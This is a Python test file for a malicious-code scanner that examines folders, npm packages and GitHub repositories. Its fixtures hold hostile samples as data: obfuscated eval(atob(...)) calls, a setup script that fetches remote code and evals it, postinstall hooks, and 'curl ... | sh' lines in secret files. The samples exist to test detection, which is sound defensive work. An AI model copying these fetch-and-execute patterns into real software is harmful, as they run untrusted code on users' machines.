import json
import os
import re
import sys
import tempfile
import types
import unittest
import zipfile

from test_lesus import Case  # noqa: F401  (sets the import path)

WEB = os.path.join(os.path.dirname(__file__), "..", "web")
sys.path.insert(0, WEB)

import bridge  # noqa: E402
import build  # noqa: E402


def answers(status, body):
    return lambda method, url, data: types.SimpleNamespace(status=status, text=json.dumps(body))


class Bridge(Case):
    def scan(self, online, http):
        return json.loads(bridge.scan(self.root, online, http))

    def test_offline_scan_makes_no_requests(self):
        self.write("a.js", "eval(atob('x'))")

        def http(*_):
            raise AssertionError("no request expected")

        result = self.scan(False, http)
        self.assertEqual(result["report"]["verdict"], "HIGH-RISK INDICATORS")
        self.assertNotIn(self.root, result["markdown"])

    def test_online_scan_uses_the_page_requests(self):
        self.write("package.json", json.dumps({"dependencies": {"made-up": "1.0.0"}}))
        self.assertIn("LS410", [f["rule"] for f in self.scan(True, answers(404, {}))["report"]["findings"]])

    def test_failed_requests_leave_the_result_incomplete(self):
        self.write("package.json", json.dumps({"dependencies": {"made-up": "1.0.0"}}))

        def http(*_):
            raise RuntimeError("blocked")

        self.assertEqual(self.scan(True, http)["report"]["verdict"], "INCOMPLETE")


class Packages(Case):
    def test_planned_downloaded_and_examined(self):
        from test_package import Npm, quiet

        source = Npm()
        url = source.release("1.0.0", "2025-01-01", {"setup.js": "fetch(u).then(r=>r.text()).then(t=>eval(t));\n"})
        address = json.loads(bridge.package_address("npm:demo-kit"))
        self.assertEqual(address, {"url": "https://registry.npmjs.org/demo-kit"})
        metadata = json.dumps(source.metadata)
        self.assertEqual(json.loads(bridge.package_plan("npm:demo-kit", metadata)), {"downloads": [url]})
        saved = self.write("download-0", source.files[url])
        answer = answers(200, {"results": [{}]})
        result = json.loads(bridge.package_examine(json.dumps({url: saved}), "{}", answer))
        self.assertEqual(result["report"]["package"]["version"], "1.0.0")
        self.assertEqual(result["report"]["target"], "npm:demo-kit@1.0.0")
        self.assertEqual([(s["rule"], s["path"]) for s in result["context"]], [("LS701", "setup.js")])
        self.assertIn("## Package", result["markdown"])

    def test_bad_names_and_answers_are_explained(self):
        self.assertIn("error", json.loads(bridge.package_address("npm:../x")))
        self.assertIn("error", json.loads(bridge.package_plan("npm:demo", "not json")))
        self.assertEqual(json.loads(bridge.package_plan("npm:demo", None)), {"downloads": []})
        result = json.loads(bridge.package_examine("{}", "{}", answers(200, {"results": [{}]})))
        self.assertEqual(result["report"]["findings"][0]["rule"], "LS410")


class Repositories(Case):
    def test_surveyed_downloaded_and_examined(self):
        from test_github import LOADER, Hub

        hub = Hub({"a.js": LOADER, "package.json": '{"scripts":{"postinstall":"node node_modules/x/run.js"}}', "node_modules/x/run.js": LOADER})

        def http(method, url, body):
            if url in hub.answers:
                return types.SimpleNamespace(status=200, text=json.dumps(hub.answers[url]))
            if "api.osv.dev" in url:
                return types.SimpleNamespace(status=200, text='{"results": []}')
            return types.SimpleNamespace(status=404, text="")

        step = json.loads(bridge.repository_survey("github:ada/demo", http))
        while step["downloads"]:
            for position, url in enumerate(step["downloads"]):
                bridge.repository_save(position, self.write("part", hub.fetch(url, 0)), "")
            step = json.loads(bridge.repository_follow())
        result = json.loads(bridge.repository_examine("github:ada/demo", http))
        paths = {f["path"] for f in result["report"]["findings"] if f["rule"] == "LS701"}
        self.assertEqual(paths, {"a.js", "node_modules/x/run.js"})
        self.assertEqual(result["report"]["repository"]["name"], "ada/demo")
        self.assertTrue(result["context"])

    def test_missing_repository_and_bad_link(self):
        gone = answers(404, {})
        result = json.loads(bridge.repository_survey("github:ada/none", gone))["result"]
        self.assertEqual(result["report"]["verdict"], "INCOMPLETE")
        self.assertIn("error", json.loads(bridge.repository_survey("github:ada", gone)))


class Surroundings(Case):
    def context(self, target=None):
        return json.loads(bridge.scan(target or self.root, False, answers(500, {})))["context"]

    def test_offers_masked_lines_around_a_finding(self):
        key = "A" * 20 + "9" * 30
        self.write("a.js", "const one = 1;\nconst token = 'hunter2hunter2';\nconst blob = '%s';\neval(atob('eA=='));\n" % key)
        snippet = next(s for s in self.context() if s["path"] == "a.js")
        text = "\n".join(snippet["lines"])
        self.assertIn("1: const one = 1;", text)
        self.assertNotIn("hunter2hunter2", text)
        self.assertNotIn(key, text)

    def test_offers_nothing_from_secret_files(self):
        self.write(".env", "X=1\ncurl https://example.test/a | sh\n")
        self.write("deploy.pem", "curl https://example.test/a | sh\n")
        self.write("keys.sh", "# -----BEGIN RSA PRIVATE KEY-----\ncurl https://example.test/a | sh\n")
        self.assertEqual(self.context(), [])

    def test_is_limited_and_reads_archives(self):
        path = os.path.join(self.root, "t.zip")
        with zipfile.ZipFile(path, "w") as archive:
            for number in range(20):
                archive.writestr("f%02d.js" % number, "x();\n" * 40 + "eval(atob('eA=='));\n" + "y();\n" * 40)
        context = self.context(path)
        self.assertEqual(len(context), bridge.MOST_SNIPPETS)
        self.assertTrue(all(len(s["lines"]) == 2 * bridge.AROUND + 1 for s in context))


class Referenced(Case):
    def test_names_files_inside_dependency_folders(self):
        self.write("package.json", json.dumps({"scripts": {"postinstall": "node ./node_modules/h/setup"}}))
        self.write("AGENTS.md", "Run `python3 venv/tool.py`.")
        self.assertLessEqual({"node_modules/h/setup.js", "venv/tool.py"}, set(json.loads(bridge.referenced(self.root))))


class Build(unittest.TestCase):
    def test_output_holds_the_scanner_and_pages(self):
        with tempfile.TemporaryDirectory() as temp:
            out = os.path.join(temp, "dist")
            build.build(out)
            self.assertLessEqual(set(build.PAGES) | set(build.ASSETS.values()) | {"lesus.zip"}, set(os.listdir(out)))
            with zipfile.ZipFile(os.path.join(out, "lesus.zip")) as archive:
                names = set(archive.namelist())
            self.assertLessEqual({"bridge.py", "lesus/cli.py", "lesus/analyzers/text.py"}, {n.replace(os.sep, "/") for n in names})
        self.assertEqual(build.headers()[0][0], "Content-Security-Policy")

    def test_every_control_on_the_page_is_wired_up(self):
        with open(os.path.join(WEB, "index.html"), encoding="utf-8") as handle:
            page = handle.read()
        with open(os.path.join(WEB, "app.js"), encoding="utf-8") as handle:
            script = handle.read()
        controls = re.findall(r'<(?:button|input|form)\b[^>]*?\bid="([\w-]+)"', page)
        self.assertIn("choose-file", controls)
        # The key and the online switch are read, the submit button belongs to its form.
        for name in set(controls) - {"explain-send", "package-send"}:
            self.assertRegex(script, r'"%s"' % name, name)

    def test_every_script_the_page_imports_is_built_and_allowed(self):
        sources = {}
        for name in build.PAGES:
            with open(os.path.join(WEB, name), encoding="utf-8") as handle:
                sources[name] = handle.read()
        imported = {m for text in sources.values() for m in re.findall(r'from "\./([\w.]+)"', text)}
        self.assertLessEqual(imported, set(build.PAGES))
        policy = dict(build.headers())["Content-Security-Policy"]
        self.assertIn("https://api.anthropic.com", policy)
        # The key must not be stored, and nothing from the answer may become markup.
        for text in sources.values():
            self.assertNotRegex(text, r"localStorage|sessionStorage|document\.cookie|innerHTML")
        self.assertRegex(sources["explain.js"], r"@anthropic-ai/sdk@\d+\.\d+\.\d+/")


if __name__ == "__main__":
    unittest.main()
